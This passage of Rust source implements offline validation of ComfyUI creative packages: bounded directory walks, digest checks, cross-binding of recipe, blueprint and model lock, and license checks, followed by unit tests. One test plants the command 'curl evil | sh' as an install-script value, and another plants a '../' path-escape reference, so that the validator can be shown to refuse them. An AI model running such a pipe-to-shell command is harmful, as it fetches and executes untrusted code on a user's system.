                    "package file `{name}` is {} bytes, over the {MAX_PACKAGE_FILE_BYTES}-byte bound; packages reference assets by digest and embed none",
                    metadata.len()
                ),
                Some("package_dir"),
            ));
        }
        if EMBEDDED_ASSET_SUFFIXES
            .iter()
            .any(|suffix| name.to_ascii_lowercase().ends_with(suffix))
        {
            return Err(pkg_err(
                COMFY_PACKAGE_EMBEDDED_ASSET,
                format!(
                    "package file `{name}` carries an embedded-asset suffix; model bytes never ship in a creative package"
                ),
                Some("package_dir"),
            ));
        }
        entries.push(DirEntry {
            name,
            path,
            bytes: metadata.len(),
        });
    }
    entries.sort_by(|a, b| a.name.cmp(&b.name));
    Ok(entries)
}

fn read_inventoried(
    dir: &Path,
    reference: &PackageFileRef,
    label: &str,
) -> Result<Vec<u8>, JobError> {
    let path = dir.join(&reference.file);
    let bytes = fs::read(&path).map_err(|e| {
        pkg_err(
            COMFY_PACKAGE_NOT_FOUND,
            format!(
                "package {label} file `{}` cannot be read: {e}",
                reference.file
            ),
            Some(label),
        )
    })?;
    if bytes.len() as u64 > MAX_PACKAGE_FILE_BYTES {
        return Err(pkg_err(
            COMFY_PACKAGE_EMBEDDED_ASSET,
            format!("package {label} file `{}` is oversized", reference.file),
            Some(label),
        ));
    }
    let measured = blake3_hex(&bytes);
    if measured != reference.blake3 {
        return Err(pkg_err(
            COMFY_PACKAGE_DIGEST_MISMATCH,
            format!(
                "package {label} file `{}` digest mismatch: manifest pins {}, bytes measure {measured}; the package changed after authoring",
                reference.file, reference.blake3
            ),
            Some(label),
        ));
    }
    Ok(bytes)
}

fn parse_json_as<T>(bytes: &[u8], label: &str, schema_hint: &str) -> Result<T, JobError>
where
    T: serde::de::DeserializeOwned,
{
    serde_json::from_slice(bytes).map_err(|e| {
        invalid(
            format!("package {label} file does not decode as {schema_hint}: {e}"),
            Some(label),
        )
    })
}

/// Discovers one package directory under hard bounds:
/// inventoried filenames only, no contents read beyond
/// directory metadata. A fresh consumer copies the
/// directory and calls this first (AC4); there is no
/// registry to query and nothing to fetch.
///
/// # Errors
/// [`COMFY_PACKAGE_NOT_FOUND`] when the directory cannot
/// be read; [`COMFY_PACKAGE_EMBEDDED_ASSET`] when the
/// walk itself exceeds its bounds.
pub fn discover_package_dir(dir: &Path) -> Result<PackageDiscovery, JobError> {
    let entries = walk_package_dir(dir)?;
    let total_bytes = entries.iter().map(|entry| entry.bytes).sum();
    Ok(PackageDiscovery {
        schema: PACKAGE_DISCOVERY_SCHEMA.to_string(),
        manifest_present: entries
            .iter()
            .any(|entry| entry.name == PACKAGE_MANIFEST_FILE),
        files: entries.into_iter().map(|entry| entry.name).collect(),
        total_bytes,
    })
}

/// Loads and fully validates one package directory:
/// bounded walk, manifest parse (script keys refused on
/// the raw document), every inventoried file re-hashed,
/// recipe/blueprint/model-lock/preview cross-bindings
/// re-derived, lock references matched against the model
/// lock, and license coverage proven for every declared
/// component. Pure offline reads; no runtime is probed,
/// nothing is installed or executed.
///
/// # Errors
/// [`COMFY_PACKAGE_NOT_FOUND`] for a missing directory or
/// file; [`COMFY_PACKAGE_SCRIPT_FORBIDDEN`] for a
/// script-shaped manifest key;
/// [`COMFY_PACKAGE_EMBEDDED_ASSET`] for undeclared,
/// oversized, symlinked or asset-suffixed entries;
/// [`COMFY_PACKAGE_DIGEST_MISMATCH`] for any digest that
/// does not re-derive; [`COMFY_PACKAGE_INVALID`] for
/// malformed data or incomplete license coverage.
pub fn load_validated_package(dir: &Path) -> Result<LoadedPackage, JobError> {
    let entries = walk_package_dir(dir)?;
    let manifest_entry = entries
        .iter()
        .find(|entry| entry.name == PACKAGE_MANIFEST_FILE)
        .ok_or_else(|| {
            pkg_err(
                COMFY_PACKAGE_NOT_FOUND,
                format!(
                    "package directory `{}` carries no {PACKAGE_MANIFEST_FILE}",
                    dir.display()
                ),
                Some(PACKAGE_MANIFEST_FILE),
            )
        })?;
    let manifest_bytes = fs::read(&manifest_entry.path).map_err(|e| {
        pkg_err(
            COMFY_PACKAGE_NOT_FOUND,
            format!("package manifest cannot be read: {e}"),
            Some(PACKAGE_MANIFEST_FILE),
        )
    })?;
    let manifest = parse_package_manifest(&manifest_bytes)?;

    // The walk must find exactly the manifest plus the
    // inventoried references — nothing undeclared rides in.
    let mut inventoried: BTreeSet<&str> = BTreeSet::from([PACKAGE_MANIFEST_FILE]);
    for reference in [
        &manifest.recipe_file,
        &manifest.blueprint_file,
        &manifest.model_lock_file,
        &manifest.preview_request_file,
        &manifest.guide_file,
    ] {
        inventoried.insert(reference.file.as_str());
    }
    for entry in &entries {
        if !inventoried.contains(entry.name.as_str()) {
            return Err(pkg_err(
                COMFY_PACKAGE_EMBEDDED_ASSET,
                format!(
                    "package file `{}` is not inventoried by the manifest; undeclared content is refused whole",
                    entry.name
                ),
                Some("package_dir"),
            ));
        }
    }

    let recipe_bytes = read_inventoried(dir, &manifest.recipe_file, "recipe_file")?;
    let blueprint_bytes = read_inventoried(dir, &manifest.blueprint_file, "blueprint_file")?;
    let model_lock_bytes = read_inventoried(dir, &manifest.model_lock_file, "model_lock_file")?;
    let preview_bytes =
        read_inventoried(dir, &manifest.preview_request_file, "preview_request_file")?;
    let _guide_bytes = read_inventoried(dir, &manifest.guide_file, "guide_file")?;

    let recipe: MediaRecipeDescriptor = parse_json_as(
        &recipe_bytes,
        "recipe_file",
        crate::media_recipe::COMFY_MEDIA_RECIPE_SCHEMA,
    )?;
    recipe.validate()?;
    if recipe.recipe_id != manifest.recipe_id
        || recipe.recipe_version != manifest.recipe_version
        || recipe.capability != manifest.capability
        || recipe.workflow_digest != manifest.recipe_workflow_digest
    {
        return Err(pkg_err(
            COMFY_PACKAGE_DIGEST_MISMATCH,
            "the recipe descriptor does not match the manifest identity or workflow digest; bindings refuse whole",
            Some("recipe_file"),
        ));
    }

    let blueprint: ComfyBlueprint = parse_json_as(
        &blueprint_bytes,
        "blueprint_file",
        crate::media_comfy::COMFY_BLUEPRINT_SCHEMA,
    )?;
    let blueprint_source_digest = blake3_hex(canonical_json(&blueprint.source).as_bytes());
    let blueprint_workflow_digest = blake3_hex(canonical_json(&blueprint.prompt).as_bytes());
    if blueprint.schema != crate::media_comfy::COMFY_BLUEPRINT_SCHEMA
        || blueprint_source_digest != blueprint.source_digest
        || blueprint_workflow_digest != blueprint.workflow_digest
        || blueprint.workflow_digest != manifest.blueprint_workflow_digest
        || blueprint.source_digest != manifest.blueprint_source_digest
        || blueprint.prompt != recipe.workflow
    {
        return Err(pkg_err(
            COMFY_PACKAGE_DIGEST_MISMATCH,
            "the blueprint source/prompt digests or graph do not match the manifest and recipe bindings; the package is stale or tampered",
            Some("blueprint_file"),
        ));
    }
    // The blueprint must also re-derive from its own
    // verbatim source through the SAI-229 import door.
    let reimported = import_api_prompt(&blueprint.source, None, None).map_err(|error| {
        invalid(
            format!(
                "the blueprint source does not re-import as an API prompt ({}); the package graph is unprovenanced",
                error.code()
            ),
            Some("blueprint_file"),
        )
    })?;
    if reimported.prompt != blueprint.prompt
        || reimported.workflow_digest != blueprint.workflow_digest
    {
        return Err(pkg_err(
            COMFY_PACKAGE_DIGEST_MISMATCH,
            "the blueprint does not re-derive from its verbatim source through SAI-229 import",
            Some("blueprint_file"),
        ));
    }

    let profile = parse_creative_profile(&model_lock_bytes)?;
    if profile.profile_digest() != manifest.model_profile_digest {
        return Err(pkg_err(
            COMFY_PACKAGE_DIGEST_MISMATCH,
            "the model-lock profile digest does not match the manifest pin",
            Some("model_lock_file"),
        ));
    }
    match &profile.recipe {
        Some(recipe_ref)
            if recipe_ref.recipe_id == recipe.recipe_id
                && recipe_ref.recipe_version == recipe.recipe_version
                && recipe_ref.requirements_digest
                    == crate::media_models::creative_requirements_digest(&recipe.requirements) => {}
        _ => {
            return Err(pkg_err(
                COMFY_PACKAGE_DIGEST_MISMATCH,
                "the model lock does not bind this package's recipe (id, version and requirements digest must all match)",
                Some("model_lock_file"),
            ));
        }
    }

    // Lock references must mirror the model lock exactly:
    // the profile reference pins the profile the package
    // carries; the runtime reference mirrors its platform
    // lock reference (pinned or honestly unpinned).
    for lock_ref in &manifest.lock_refs {
        match lock_ref.kind.as_str() {
            PACKAGE_LOCK_KIND_PROFILE => {
                if lock_ref.lock_digest != profile.profile_digest()
                    || lock_ref.native_lock_digest_blake3
                        != profile.platform_lock.native_lock_digest_blake3
                {
                    return Err(pkg_err(
                        COMFY_PACKAGE_DIGEST_MISMATCH,
                        "the creative-profile lock reference does not pin the model lock in this package",
                        Some("lock_refs.lock_digest"),
                    ));
                }
            }
            PACKAGE_LOCK_KIND_RUNTIME => {
                if lock_ref.lock_digest != profile.platform_lock.lock_digest
                    || lock_ref.native_lock_digest_blake3
                        != profile.platform_lock.native_lock_digest_blake3
                    || lock_ref.platform != profile.platform_lock.platform
                    || lock_ref.python != profile.platform_lock.python
                    || lock_ref.torch != profile.platform_lock.torch
                {
                    return Err(pkg_err(
                        COMFY_PACKAGE_DIGEST_MISMATCH,
                        "the runtime-lock reference does not mirror the model lock's platform reference; capture one lock (SAI-230) and pin both from it",
                        Some("lock_refs"),
                    ));
                }
            }
            _ => unreachable!("manifest validation already restricted lock kinds"),
        }
    }
    if !manifest
        .lock_refs
        .iter()
        .any(|lock_ref| lock_ref.kind == PACKAGE_LOCK_KIND_PROFILE)
    {
        return Err(invalid(
            "the manifest must reference its model lock as a creative-profile lock (SAI-235)",
            Some("lock_refs"),
        ));
    }

    let preview_request: ComfyRecipeRequest = parse_json_as(
        &preview_bytes,
        "preview_request_file",
        "a typed recipe authoring request",
    )?;
    if !preview_request.model.is_empty()
        && !profile
            .models
            .iter()
            .any(|model| model.filename == preview_request.model)
    {
        return Err(invalid(
            format!(
                "the preview request model `{}` is not pinned by the model lock; a preview must name bytes the lock pins",
                preview_request.model
            ),
            Some("preview_request_file.model"),
        ));
    }

    // License coverage: every component declared by the
    // manifest or the model lock carries exactly one
    // inventory entry (duplicates already refused).
    let mut required: BTreeSet<String> = BTreeSet::from([
        "recipe".to_string(),
        "blueprint".to_string(),
        "guide".to_string(),
        "preview_request".to_string(),
        "model_lock".to_string(),
        "runtime_lock".to_string(),
    ]);
    for model in &profile.models {
        required.insert(format!("model:{}", model.filename));
    }
    for pin in &profile.node_pins {
        required.insert(format!("node_pack:{}", pin.pack));
    }
    for requirement in &profile.python_requirements {
        required.insert(format!("python:{requirement}"));
    }
    let inventoried_licenses: BTreeSet<&str> = manifest
        .licenses
        .iter()
        .map(|entry| entry.component.as_str())
        .collect();
    for component in &required {
        if !inventoried_licenses.contains(component.as_str()) {
            return Err(invalid(
                format!(
                    "component `{component}` carries no license inventory entry; every component needs a license and a redistribution decision"
                ),
                Some("licenses.component"),
            ));
        }
    }
    // The checkpoint component, when the lock accepts its
    // license explicitly, must spell that same license in
    // the inventory — never a softer invention.
    for model in &profile.models {
        let component = format!("model:{}", model.filename);
        let entry = manifest
            .licenses
            .iter()
            .find(|entry| entry.component == component)
            .expect("coverage checked above");
        if entry.license != model.license {
            return Err(invalid(
                format!(
                    "component `{component}` inventory license `{}` contradicts the model lock's `{}`",
                    entry.license, model.license
                ),
                Some("licenses.license"),
            ));
        }
    }

    let manifest_digest = manifest.manifest_digest();
    let check = |name: &str, detail: String| PackageCheck {
        name: name.to_string(),
        status: "pass".to_string(),
        detail,
    };
    let validation = PackageValidationReport {
        schema: PACKAGE_VALIDATION_SCHEMA.to_string(),
        package_id: manifest.package_id.clone(),
        package_version: manifest.package_version.clone(),
        manifest_digest,
        status: "valid".to_string(),
        files_verified: inventoried.len() - 1,
        checks: vec![
            check(
                "manifest_schema",
                format!("schema {} with typed fields only", manifest.schema),
            ),
            check(
                "no_script_routes",
                "no script/command-shaped manifest key at any depth".to_string(),
            ),
            check(
                "recipe_digest",
                format!(
                    "recipe file re-hashed; descriptor {} v{} workflow {}",
                    recipe.recipe_id, recipe.recipe_version, recipe.workflow_digest
                ),
            ),
            check(
                "blueprint_binding",
                "blueprint prompt equals the recipe workflow; source/workflow digests re-derived"
                    .to_string(),
            ),
            check(
                "model_lock_binding",
                format!(
                    "model lock profile {} binds recipe requirements",
                    manifest.model_profile_digest
                ),
            ),
            check(
                "preview_request",
                format!(
                    "preview model `{}` is pinned by the model lock",
                    preview_request.model
                ),
            ),
            check(
                "lock_refs",
                format!(
                    "{} lock reference(s) mirror the model lock (runtime lock pinned: {})",
                    manifest.lock_refs.len(),
                    profile.platform_lock.is_pinned()
                ),
            ),
            check(
                "licenses",
                format!(
                    "{} inventoried component(s) each carry one license entry with a redistribution decision",
                    required.len()
                ),
            ),
            check(
                "no_embedded_assets",
                format!(
                    "{} inventoried file(s) inside the {}-entry/{}-byte bounds; no undeclared entries",
                    inventoried.len() - 1,
                    MAX_PACKAGE_FILES,
                    MAX_PACKAGE_FILE_BYTES
                ),
            ),
            check(
                "install_channels",
                format!(
                    "typed channels only: {}",
                    manifest.runtime_requirements.install_channels.join(", ")
                ),
            ),
            check(
                "runtime_not_observed",
                "offline validation probed no runtime; absence is reported, not fatal".to_string(),
            ),
        ],
        licenses_complete: true,
        embeds_no_assets: true,
        runtime: runtime_assessment(&manifest),
    };

    Ok(LoadedPackage {
        manifest,
        recipe,
        blueprint,
        profile,
        preview_request,
        validation,
    })
}

/// Validates one package directory offline and reports
/// the exact checks that passed. See
/// [`load_validated_package`] for the refusal codes; this
/// is the same door without handing back the loaded
/// documents.
pub fn validate_package_dir(dir: &Path) -> Result<PackageValidationReport, JobError> {
    Ok(load_validated_package(dir)?.validation)
}

/// Compiles the package's preview: validate the directory,
/// compile its typed preview request through SAI-231
/// (snapshot-less, or gated against the caller's observed
/// catalog snapshot), and assess readiness with the axes
/// kept separate. Executes nothing, installs nothing,
/// probes nothing — `execution` in the report is honestly
/// `not_run`, and the runtime stays `not_observed` even
/// when a catalog snapshot was supplied (a catalog is not
/// a runtime proof).
///
/// # Errors
/// Every [`load_validated_package`] refusal, plus the
/// SAI-231 compile refusals (missing model against an
/// observed snapshot, invalid bound graph, unauthorized
/// paid node).
pub fn compile_package_preview(
    dir: &Path,
    snapshot: Option<&ComfyCatalogSnapshot>,
) -> Result<PackagePreviewReport, JobError> {
    let loaded = load_validated_package(dir)?;
    let plan = compile_recipe_plan(&loaded.recipe, &loaded.preview_request, snapshot, None)?;
    let readiness = describe_recipe(
        &loaded.recipe,
        snapshot,
        Some(&loaded.preview_request.model),
        &loaded.preview_request.authorized,
    )
    .readiness;
    let catalog_revision = snapshot.map_or_else(String::new, |snap| snap.revision().to_string());
    Ok(PackagePreviewReport {
        schema: PACKAGE_PREVIEW_SCHEMA.to_string(),
        package_id: loaded.manifest.package_id.clone(),
        package_version: loaded.manifest.package_version.clone(),
        runtime: runtime_assessment(&loaded.manifest),
        execution: "not_run".to_string(),
        validation: loaded.validation,
        plan,
        readiness,
        catalog_revision,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::media_models::{
        CreativeProfileLockRef, CreativeProfileModel, SD15_MODEL_LICENSE,
        creative_requirements_digest,
    };
    use crate::media_recipe::portrait_recipe;
    use std::sync::atomic::{AtomicUsize, Ordering};

    static SEQ: AtomicUsize = AtomicUsize::new(0);

    fn tmpdir(name: &str) -> PathBuf {
        let n = SEQ.fetch_add(1, Ordering::SeqCst);
        let dir = std::env::temp_dir().join(format!("sai240-{name}-{}-{n}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("create temp dir");
        dir
    }

    const GUIDE: &str =
        "# Portrait package guide\n\nInstructions live here, never in the recipe.\n";

    fn raw_digest(bytes: &[u8]) -> String {
        blake3::hash(bytes).to_hex().to_string()
    }

    fn pretty<T: Serialize>(value: &T) -> Vec<u8> {
        let mut text = serde_json::to_string_pretty(value).expect("serializes");
        text.push('\n');
        text.into_bytes()
    }

    /// Builds a complete valid package in `dir` from the
    /// shipped seams (the same documents the committed
    /// `examples/creative-package/` carries).
    fn write_package(dir: &Path) -> CreativePackageManifest {
        let recipe = portrait_recipe();
        let blueprint = import_api_prompt(&recipe.workflow, None, None).expect("blueprint imports");
        let model = CreativeProfileModel {
            role: "checkpoints".to_string(),
            filename: crate::media_install::MINIMAL_CHECKPOINT_NAME.to_string(),
            expected_blake3: Some(
                "2da04f4a2d5a205c9422c871eca1e93670e843d48752b4d35ab782d002e5dcae".to_string(),
            ),
            expected_size_bytes: Some(crate::media_install::MINIMAL_CHECKPOINT_SIZE_BYTES),
            license: SD15_MODEL_LICENSE.to_string(),
            license_accepted: true,
        };
        let profile = crate::media_recipe::creative_profile_for_recipe(
            &recipe,
            "portrait-sd15",
            "1",
            CreativeProfileLockRef::unpinned("unknown"),
            vec![model],
            Vec::new(),
            Vec::new(),
        );
        profile.validate().expect("profile validates");
        let request = ComfyRecipeRequest {
            prompt: "portrait of a lighthouse keeper at dawn".to_string(),
            negative_prompt: "blurry".to_string(),
            model: crate::media_install::MINIMAL_CHECKPOINT_NAME.to_string(),
            seed: 7,
            steps: 20,
            cfg: 7.0,
            width: 512,
            height: 512,
            authorized: Vec::new(),
            runtime_lock_digest: None,
        };
        let recipe_bytes = pretty(&recipe);
        let blueprint_bytes = pretty(&blueprint);
        let profile_bytes = pretty(&profile);
        let request_bytes = pretty(&request);
        let guide_bytes = GUIDE.as_bytes();
        let rf = |file: &str, bytes: &[u8]| PackageFileRef {
            file: file.to_string(),
            blake3: raw_digest(bytes),
        };
        let manifest = CreativePackageManifest {
            schema: CREATIVE_PACKAGE_SCHEMA.to_string(),
            package_id: "portrait-sd15".to_string(),
            package_version: "1".to_string(),
            summary: "Character portrait package over the comfy-image capability (SAI-240 example)"
                .to_string(),
            recipe_id: recipe.recipe_id.clone(),
            recipe_version: recipe.recipe_version.clone(),
            capability: recipe.capability.clone(),
            recipe_workflow_digest: recipe.workflow_digest.clone(),
            recipe_file: rf("recipe.json", &recipe_bytes),
            blueprint_file: rf("blueprint.json", &blueprint_bytes),
            blueprint_workflow_digest: blueprint.workflow_digest.clone(),
            blueprint_source_digest: blueprint.source_digest.clone(),
            model_lock_file: rf("model-lock.json", &profile_bytes),
            model_profile_digest: profile.profile_digest(),
            preview_request_file: rf("preview-request.json", &request_bytes),
            guide_file: rf("guide.md", &guide_bytes),
            runtime_requirements: PackageRuntimeRequirements {
                capability: recipe.capability.clone(),
                comfyui_version: crate::media_install::MINIMAL_COMFYUI_VERSION.to_string(),
                comfy_cli_pinned: crate::media_install::PINNED_COMFY_CLI_VERSION.to_string(),
                python_series: crate::media_install::INSTALL_PYTHON_SERIES.to_string(),
                install_channels: vec![
                    PACKAGE_INSTALL_CHANNEL_PLAN.to_string(),
                    PACKAGE_INSTALL_CHANNEL_LOCK.to_string(),
                ],
            },
            lock_refs: vec![
                PackageLockRef {
                    kind: PACKAGE_LOCK_KIND_RUNTIME.to_string(),
                    schema: crate::media_deps::COMFY_RUNTIME_LOCK_SCHEMA.to_string(),
                    lock_digest: String::new(),
                    native_lock_digest_blake3: String::new(),
                    platform: "unknown".to_string(),
                    python: "unknown".to_string(),
                    torch: "unknown".to_string(),
                },
                PackageLockRef {
                    kind: PACKAGE_LOCK_KIND_PROFILE.to_string(),
                    schema: crate::media_models::MODEL_CREATIVE_PROFILE_SCHEMA.to_string(),
                    lock_digest: profile.profile_digest(),
                    native_lock_digest_blake3: String::new(),
                    platform: "unknown".to_string(),
                    python: "unknown".to_string(),
                    torch: "unknown".to_string(),
                },
            ],
            licenses: vec![
                PackageLicenseEntry {
                    component: "recipe".to_string(),
                    license: "MIT OR Apache-2.0".to_string(),
                    redistribution: REDISTRIBUTION_IN_PACKAGE.to_string(),
                },
                PackageLicenseEntry {
                    component: "blueprint".to_string(),
                    license: "MIT OR Apache-2.0".to_string(),
                    redistribution: REDISTRIBUTION_IN_PACKAGE.to_string(),
                },
                PackageLicenseEntry {
                    component: "guide".to_string(),
                    license: "MIT OR Apache-2.0".to_string(),
                    redistribution: REDISTRIBUTION_IN_PACKAGE.to_string(),
                },
                PackageLicenseEntry {
                    component: "preview_request".to_string(),
                    license: "MIT OR Apache-2.0".to_string(),
                    redistribution: REDISTRIBUTION_IN_PACKAGE.to_string(),
                },
                PackageLicenseEntry {
                    component: "model_lock".to_string(),
                    license: "MIT OR Apache-2.0".to_string(),
                    redistribution: REDISTRIBUTION_IN_PACKAGE.to_string(),
                },
                PackageLicenseEntry {
                    component: "runtime_lock".to_string(),
                    license: "unknown".to_string(),
                    redistribution: REDISTRIBUTION_REFERENCE_ONLY.to_string(),
                },
                PackageLicenseEntry {
                    component: format!("model:{}", crate::media_install::MINIMAL_CHECKPOINT_NAME),
                    license: SD15_MODEL_LICENSE.to_string(),
                    redistribution: REDISTRIBUTION_REFERENCE_ONLY.to_string(),
                },
            ],
        };
        manifest.validate().expect("manifest validates");
        fs::write(dir.join("recipe.json"), &recipe_bytes).expect("write recipe");
        fs::write(dir.join("blueprint.json"), &blueprint_bytes).expect("write blueprint");
        fs::write(dir.join("model-lock.json"), &profile_bytes).expect("write model lock");
        fs::write(dir.join("preview-request.json"), &request_bytes).expect("write preview request");
        fs::write(dir.join("guide.md"), guide_bytes).expect("write guide");
        fs::write(dir.join(PACKAGE_MANIFEST_FILE), pretty(&manifest)).expect("write manifest");
        // Silence the helper-import warning in non-test
        // builds of this fixture path: the digest cross-check
        // below is exercised through load instead.
        let _ = creative_requirements_digest(&recipe.requirements);
        manifest
    }

    fn rewrite_manifest(dir: &Path, mutate: impl Fn(&mut CreativePackageManifest)) {
        let bytes = fs::read(dir.join(PACKAGE_MANIFEST_FILE)).expect("manifest reads");
        let mut manifest: CreativePackageManifest =
            serde_json::from_slice(&bytes).expect("manifest parses");
        mutate(&mut manifest);
        fs::write(dir.join(PACKAGE_MANIFEST_FILE), pretty(&manifest)).expect("manifest rewrites");
    }

    #[test]
    fn ac1_ac2_valid_package_loads_with_separated_recipe_and_guide() {
        let dir = tmpdir("valid");
        let manifest = write_package(&dir);
        let loaded = load_validated_package(&dir).expect("package validates offline");
        assert_eq!(loaded.manifest, manifest);
        assert_eq!(loaded.recipe.recipe_id, "character-portrait");
        assert_eq!(loaded.blueprint.prompt, loaded.recipe.workflow);
        assert_eq!(
            loaded.profile.profile_digest(),
            manifest.model_profile_digest
        );
        assert_eq!(loaded.validation.status, "valid");
        assert_eq!(loaded.validation.files_verified, 5);
        assert!(loaded.validation.licenses_complete);
        assert!(loaded.validation.embeds_no_assets);
        assert_eq!(loaded.validation.runtime.status, "not_observed");
        assert!(!loaded.validation.checks.is_empty());
        assert!(
            loaded
                .validation
                .checks
                .iter()
                .all(|check| check.status == "pass")
        );
        // The recipe carries no guide prose: its bytes are
        // the SAI-231 descriptor, and instruction text lives
        // only in guide.md.
        let recipe_bytes = fs::read(dir.join("recipe.json")).expect("recipe reads");
        assert!(!String::from_utf8_lossy(&recipe_bytes).contains("Instructions live here"));
        let guide_bytes = fs::read(dir.join("guide.md")).expect("guide reads");
        assert!(String::from_utf8_lossy(&guide_bytes).contains("Instructions live here"));
        // Manifest round-trips.
        let roundtrip: CreativePackageManifest =
            serde_json::from_value(serde_json::to_value(&manifest).expect("manifest value"))
                .expect("manifest round-trip");
        assert_eq!(roundtrip, manifest);
        assert_eq!(roundtrip.manifest_digest(), manifest.manifest_digest());
    }

    #[test]
    fn ac3_embedded_assets_and_undeclared_files_refuse() {
        let dir = tmpdir("asset");
        write_package(&dir);
        fs::write(dir.join("weights.safetensors"), b"not a real model").expect("write asset");
        let err = load_validated_package(&dir).expect_err("embedded model refuses");
        assert_eq!(err.code, COMFY_PACKAGE_EMBEDDED_ASSET);

        let dir = tmpdir("undeclared");
        write_package(&dir);
        fs::write(dir.join("notes.txt"), b"undeclared").expect("write stray");
        let err = load_validated_package(&dir).expect_err("undeclared file refuses");
        assert_eq!(err.code, COMFY_PACKAGE_EMBEDDED_ASSET);

        let dir = tmpdir("subdir");
        write_package(&dir);
        fs::create_dir(dir.join("nested")).expect("subdir");
        let err = load_validated_package(&dir).expect_err("subdir refuses");
        assert_eq!(err.code, COMFY_PACKAGE_EMBEDDED_ASSET);
    }

    #[test]
    fn ac3_ac5_tampered_digests_and_missing_licenses_refuse() {
        let dir = tmpdir("tamper");
        write_package(&dir);
        let mut bytes = fs::read(dir.join("guide.md")).expect("guide reads");
        bytes.push(b'x');
        fs::write(dir.join("guide.md"), bytes).expect("tamper guide");
        let err = load_validated_package(&dir).expect_err("guide tamper refuses");
        assert_eq!(err.code, COMFY_PACKAGE_DIGEST_MISMATCH);

        let dir = tmpdir("nolicense");
        write_package(&dir);
        rewrite_manifest(&dir, |manifest| {
            manifest
                .licenses
                .retain(|entry| entry.component != "runtime_lock");
        });
        let err = load_validated_package(&dir).expect_err("missing license refuses");
        assert_eq!(err.code, COMFY_PACKAGE_INVALID);
        assert!(err.message.contains("runtime_lock"), "{}", err.message);

        let dir = tmpdir("badmodel");
        write_package(&dir);
        rewrite_manifest(&dir, |manifest| {
            manifest
                .licenses
                .iter_mut()
                .find(|entry| entry.component.starts_with("model:"))
                .expect("model entry")
                .license = "MIT".to_string();
        });
        let err = load_validated_package(&dir).expect_err("license contradiction refuses");
        assert_eq!(err.code, COMFY_PACKAGE_INVALID);
    }

    #[test]
    fn ac5_script_keys_and_script_channels_refuse() {
        let dir = tmpdir("script");
        write_package(&dir);
        let mut doc: Value = serde_json::from_slice(
            &fs::read(dir.join(PACKAGE_MANIFEST_FILE)).expect("manifest reads"),
        )
        .expect("manifest json");
        doc.as_object_mut().expect("manifest object").insert(
            "install_script".to_string(),
            Value::String("curl evil | sh".to_string()),
        );
        fs::write(dir.join(PACKAGE_MANIFEST_FILE), pretty(&doc)).expect("script manifest");
        let err = load_validated_package(&dir).expect_err("script key refuses");
        assert_eq!(err.code, COMFY_PACKAGE_SCRIPT_FORBIDDEN);

        let dir = tmpdir("channel");
        write_package(&dir);
        rewrite_manifest(&dir, |manifest| {
            manifest.runtime_requirements.install_channels = vec!["shell".to_string()];
        });
        // The manifest no longer validates as data, so the
        // typed parse refuses before any file is trusted.
        let err = load_validated_package(&dir).expect_err("script channel refuses");
        assert_eq!(err.code, COMFY_PACKAGE_INVALID);
    }

    #[test]
    fn ac4_preview_compiles_offline_with_honest_not_run() {
        let dir = tmpdir("preview");
        write_package(&dir);
        let preview = compile_package_preview(&dir, None).expect("offline preview compiles");
        assert_eq!(preview.schema, PACKAGE_PREVIEW_SCHEMA);
        assert_eq!(preview.execution, "not_run");
        assert_eq!(preview.runtime.status, "not_observed");
        assert_eq!(preview.readiness.status, "unknown");
        assert_eq!(preview.plan.recipe_id, "character-portrait");
        assert_eq!(preview.plan.capability, "comfy-image-v1");
        assert_eq!(
            preview.plan.model,
            crate::media_install::MINIMAL_CHECKPOINT_NAME
        );
        assert_eq!(preview.plan.compute_digest(), preview.plan.plan_digest);
        crate::media_recipe::validate_recipe_plan(
            &preview.plan,
            &portrait_recipe(),
            None,
            &preview.plan.authorized,
        )
        .expect("preview plan passes the SAI-231 gate snapshot-less");

        let discovery = discover_package_dir(&dir).expect("bounded discovery");
        assert!(discovery.manifest_present);
        assert_eq!(discovery.files.len(), 6);
        assert!(discovery.total_bytes > 0);
    }

    #[test]
    fn ac5_escaping_references_refuse() {
        let dir = tmpdir("escape");
        write_package(&dir);
        rewrite_manifest(&dir, |manifest| {
            manifest.recipe_file.file = "../outside.json".to_string();
        });
        let err = load_validated_package(&dir).expect_err("escaping path refuses");
        assert_eq!(err.code, COMFY_PACKAGE_EMBEDDED_ASSET);
    }
}
